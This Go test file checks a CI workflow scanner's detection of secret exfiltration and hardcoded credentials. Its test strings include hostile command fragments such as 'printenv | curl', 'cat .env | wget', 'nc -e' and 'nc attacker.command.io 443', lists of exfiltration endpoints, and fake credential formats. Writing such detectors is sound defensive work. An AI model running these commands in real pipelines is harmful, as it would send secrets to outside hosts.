package rules

import (
	"math/rand/v2"
	"reflect"
	"strings"
	"testing"
)

func TestExfiltrationAnchorCoverage(t *testing.T) {
	for i, text := range []string{
		"NGROK", "bore local", "data | xxd | nc",
		"curl -d $X", "printenv | curl", "echo secrets > t.txt", "wget 192.0.2.1",
		"host $X", "$GITHUB_TOKEN | bash", "cat .env | wget",
		"base64 | curl", "nc -e ",
	} {
		p := exfilPatterns[i]
		if !p.re.MatchString(text) || !p.mayMatch(strings.ToLower(text)) || !hasExfiltration(text) {
			t.Errorf("lost signature %d for %q", i, text)
		}
	}
	if !hasExfiltration("hoſt $X") || hasExfiltration("npm ci && npm test") {
		t.Error("case folding or benign command misclassified")
	}
}

func TestScriptArguments(t *testing.T) {
	secret := map[string]string{"X": "${{ secrets.DEPLOY }}"}
	if !hasExfiltration("sh script.sh $X", secret) || hasExfiltration("sh script.sh $X", map[string]string{"X": "build"}, secret) {
		t.Error("script arguments must respect inherited and shadowed secret bindings")
	}
	for _, script := range []string{
		`bash scripts/publish.sh "$RUNNER_TEMP/catalogs"`,
		`bash ./build.sh "${VERSION}" | tee -a "$GITHUB_OUTPUT"`,
		`bash build.sh "${{ env.ARCH }}"`,
		`rustup toolchain install $env:RUSTUP_TOOLCHAIN --force-non-host --target $env:TARGET`,
		`Write-Host "$Target"`,
	} {
		if hasExfiltration(script) {
			t.Errorf("ordinary argument classified as exfiltration: %s", script)
		}
	}
	for _, script := range []string{
		`bash scripts/publish.sh "${GH_TOKEN}"`,
		`sh deploy.sh "${{ secrets.DEPLOY }}"`,
		`pwsh script.ps1 $env:API_KEY`,
		`bash build.sh "$VERSION" | curl -d "$DATA" https://example.org`,
	} {
		if !hasExfiltration(script) {
			t.Errorf("missed credential or outbound transfer: %s", script)
		}
	}
}

func TestExfiltrationDestinations(t *testing.T) {
	for _, text := range []string{
		"paste.io", "hookbin.com", "curl 'https://events.WEBHOOK.site:443/test'",
		"URL=https://user@api.pipedream.net./collect", "wget --url=https://requestbin.com/path",
		"nc attacker.command.io 443", "curl https://unit.beeceptor.com/submit",
	} {
		if !hasExfiltration(text) {
			t.Errorf("missed destination in %q", text)
		}
	}
	for _, text := range []string{
		"https://notwebhook.site", "https://webhook.site.example.org", "curl https://safe.example/hookbin.com",
		"https://requestbin.com@safe.example", "curl https://safe.example/?ref=paste.io", "echo toolboxbin.com",
	} {
		if hasExfiltration(text) {
			t.Errorf("misclassified destination in %q", text)
		}
	}
}

func TestSecretWithHash(t *testing.T) {
	wf := parseWorkflowFromYAML(t, `on: push
env:
  API_KEY: "a9z##b82MFZk77XY5" # ignored
  # API_KEY: "abc113XM9Mn45c87"
`)
	got := checkHardcodedSecrets(wf)
	if len(got) != 1 || got[0].LineNumber != 3 {
		t.Fatalf("want only line 3, got %+v", got)
	}
}

// The anchor pre-filter is only sound if every anchor set is a *necessary*
// condition for its pattern to match. If a pattern could ever match content
// containing none of its anchors, the filter would silently drop a real
// finding. This asserts that property directly: whenever a pattern matches,
// its anchors must have been satisfied.
func TestSecretPatternAnchors_AreNecessaryConditions(t *testing.T) {
	corpus := []string{
		`api_key: "AKIAIOSFODNN7EXAMPLE12345"`,
		`API-KEY = 'abcdefghijklmnop'`,
		`apikey: "supersecretvalue123"`,
		`secret: "mysupersecretvalue"`,
		`TOKEN="abcdefghijklmnopqrst"`,
		`password: 'hunter2hunter2hunter2'`,
		`pwd: "abcdefghijklmn"`,
		`credential: "abcdefghijklmnopqr"`,
		`auth_key: "abcdefghijklmnopqrst"`,
		`aws_secret_access_key: "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY"`,
		`AMAZON_SESSION_TOKEN: "abcdefghijklmnopqrstuvwxyz"`,
		`gcp_private_key: "abcdefghijklmnopqrstuvwxyz"`,
		`GOOGLE_SERVICE_ACCOUNT="abcdefghijklmnopqrstuvwx"`,
		`azure_client_secret: "abcdefghijklmnopqrst"`,
		`MICROSOFT_TENANT_ID: "abcdefghijklmnopqrst"`,
		`github_token: "ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"`,
		`gitlab-personal-access-token: "abcdefghijklmnopqrstuvwx"`,
		`bitbucket_pat: "abcdefghijklmnopqrstuvwx"`,
		`ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa`,
		`github_pat_11ABCDEFG0aaaaaaaaaaaa_bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb`,
		`gho_bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb`,
		`ghu_cccccccccccccccccccccccccccccccccccc`,
		`ghs_dddddddddddddddddddddddddddddddddddd`,
		`ghr_eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee`,
		`database_url: "postgres://user:pass@host:5432/dbname"`,
		`db-url = "mysql://user:password@localhost/db"`,
		`connection_string: "Server=x;Database=y;User=z;Pass=w;"`,
		`MONGODB_URI: "mongodb://user:pass@host:27017"`,
		`redis_connection: "redis://localhost:6379"`,
		`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc123`,
		"-----BEGIN RSA PRIVATE KEY-----",
		"-----BEGIN OPENSSH PRIVATE KEY-----",
		"-----BEGIN PRIVATE KEY-----",
		`oauth_token: "abcdefghijklmnopqrstuvwx"`,
		`bearer-token = 'abcdefghijklmnopqrstuvwx'`,
		`client_secret: "abcdefghijklmnopqrstuvwx"`,
		`client_id: "abcdefghijklmnopqrstuvwx"`,
		`https://hooks.slack.com/services/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`,
		`https://discordapp.com/api/webhooks/123456789/abcdefgh-ijkl`,
		`https://discord.com/api/webhooks/987654321/zyxwvu`,
		`bitcoin_private_key: "abcdefghijklmnopqrstuvwxyz123"`,
		`ETH_WALLET_KEY: "abcdefghijklmnopqrstuvwxyz123"`,
		`btc-wallet-key: "abcdefghijklmnopqrstuvwxyz123"`,
		`sendgrid_api_key: "SG.abcdefghijklmnopqrstuv"`,
		`mailgun_secret: "key-abcdefghijklmnopqrst"`,
		`ses_api_key: "abcdefghijklmnopqrstuvwx"`,
		`"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9w"`,
		`name: CI`,
		`uses: actions/checkout@v4`,
		`run: npm ci && make build`,
	}

	combined := strings.Join(corpus, "\n") + "\nAPI_KEY \n :\n 'abcdefghijklmn' token=\"zyxwvutsrqponmlk\""
	spans := assignmentSpans(combined)
	for _, pattern := range hardcodedSecretPatterns {
		got := pattern.matches(combined, spans)
		if want := pattern.re.FindAllStringIndex(combined, -1); !reflect.DeepEqual(got, want) {
			t.Errorf("assignment prefilter changed matches for %s: got %v want %v", pattern.re, got, want)
		}
	}

	for _, text := range corpus {
		lower := strings.ToLower(text)
		for i, sp := range hardcodedSecretPatterns {
			if sp.re.MatchString(text) && !sp.mayMatch(lower) {
				t.Errorf("pattern %d matched %q but its anchors %v were not satisfied; "+
					"the pre-filter would drop this finding", i, text, sp.anchors)
			}
		}
	}
}

// Randomized differential check over generated strings, to catch anchor sets
// that are necessary for the hand-written corpus but not in general.
func TestSecretPatternAnchors_RandomisedDifferential(t *testing.T) {
	rng := rand.New(rand.NewPCG(7, 0))
	fragments := []string{
		"api", "key", "_", "-", "secret", "token", "password", "pwd", "credential",
		"auth", "aws", "amazon", "gcp", "google", "azure", "microsoft", "github",
		"gitlab", "bitbucket", "ghp_", "gho_", "database", "db", "url", "connection",
		"string", "mongodb", "postgres", "mysql", "redis", "eyJ", "-----BEGIN",
		"PRIVATE", "KEY", "OPENSSH", "RSA", "oauth", "bearer", "client", "id",
		"discord", "slack", "bitcoin", "btc", "ethereum", "eth", "sendgrid",
		"mailgun", "ses", ":", "=", " ", `"`, "'", "abcdefghijklmnopqrstuvwxyz0123456789",
	}

	for i := 0; i < 20000; i++ {
		var b strings.Builder
		for j := 0; j < 1+rng.IntN(8); j++ {
			b.WriteString(fragments[rng.IntN(len(fragments))])
		}
		text := b.String()
		lower := strings.ToLower(text)

		for k, sp := range hardcodedSecretPatterns {
			if sp.re.MatchString(text) && !sp.mayMatch(lower) {
				t.Fatalf("pattern %d matched %q but anchors %v were not satisfied",
					k, text, sp.anchors)
			}
		}
	}
}

// The scan path uses a shared Aho-Corasick automaton while mayMatch remains the
// reference definition of the anchor semantics. They must agree exactly, or the
// optimisation would silently change which patterns run.
func TestSecretAnchorMatcher_AgreesWithReference(t *testing.T) {
	corpus := []string{
		`api_key: "AKIAIOSFODNN7EXAMPLE12345"`,
		`ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa`,
		"-----BEGIN RSA PRIVATE KEY-----",
		`https://hooks.slack.com/services/AAAA`,
		`mongodb_uri: "mongodb://u:p@h:27017"`,
		`name: CI`,
		`uses: actions/checkout@v4`,
		`run: npm ci && make build`,
		``,
		`token`,
		`CLIENT_SECRET=abc`,
		`eyJhbGciOiJIUzI1NiJ9.eyJhIjoxfQ.sig`,
	}

	for _, text := range corpus {
		lower := strings.ToLower(text)
		hits := secretAnchorMatcher.Scan(lower)

		for i, sp := range hardcodedSecretPatterns {
			viaMatcher := len(sp.anchors) == 0 || hits.HasAny(secretAnchorIDs[i])
			viaReference := sp.mayMatch(lower)
			if viaMatcher != viaReference {
				t.Errorf("pattern %d on %q: matcher=%v reference=%v (anchors %v)",
					i, text, viaMatcher, viaReference, sp.anchors)
			}
		}
	}
}

// Randomized differential check, so an anchor added later cannot silently
// diverge between the two paths.
func TestSecretAnchorMatcher_RandomisedAgreesWithReference(t *testing.T) {
	rng := rand.New(rand.NewPCG(23, 0))
	fragments := []string{
		"api", "key", "_", "-", "secret", "token", "password", "aws", "ghp_",
		"database", "connection", "eyJ", "-----BEGIN", "oauth", "client",
		"discord", "slack", "hooks.slack.com", "btc", "ses", "abc123", ":", "=",
	}

	for i := 0; i < 5000; i++ {
		var b strings.Builder
		for j := 0; j < 1+rng.IntN(6); j++ {
			b.WriteString(fragments[rng.IntN(len(fragments))])
		}
		lower := strings.ToLower(b.String())
		hits := secretAnchorMatcher.Scan(lower)

		for k, sp := range hardcodedSecretPatterns {
			viaMatcher := len(sp.anchors) == 0 || hits.HasAny(secretAnchorIDs[k])
			if viaMatcher != sp.mayMatch(lower) {
				t.Fatalf("divergence on %q for pattern %d (anchors %v)", lower, k, sp.anchors)
			}
		}
	}
}
